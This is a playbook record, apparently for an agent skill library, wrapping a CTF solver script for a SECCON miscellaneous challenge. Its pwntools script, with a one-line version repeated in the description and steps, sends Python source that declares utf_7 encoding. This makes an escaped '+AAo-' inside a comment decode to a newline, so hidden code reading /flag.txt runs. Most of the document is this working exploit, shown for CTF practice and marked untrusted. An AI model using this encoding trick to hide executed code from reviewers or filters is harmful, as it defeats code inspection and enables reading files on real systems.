---
id: script-solver-1b5c16
name: solver (1f06c8)
description: -*- coding: utf_7 -*- #+AAo-print(open("/flag.txt").read())
category: misc
triggers: [solver, miscellaneous]
tools: [pwntools]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-d7c08cbe51e9
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-d7c08cbe51e9.json` (`TECH-351199DF3908C193`)
**Source validation:** `imported`

## When to use

- solver
- miscellaneous

## Steps

### 1. Review the documented script

-*- coding: utf_7 -*- #+AAo-print(open("/flag.txt").read())

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

```python
import os
import pwn

io = pwn.remote(os.getenv("SECCON_HOST"), os.getenv("SECCON_PORT"))

assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()

payload += "__EOF__"

io.sendlineafter(b"__EOF__):", payload.encode())

print(io.recvall().decode())
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`SECCON_HOST`, `SECCON_PORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
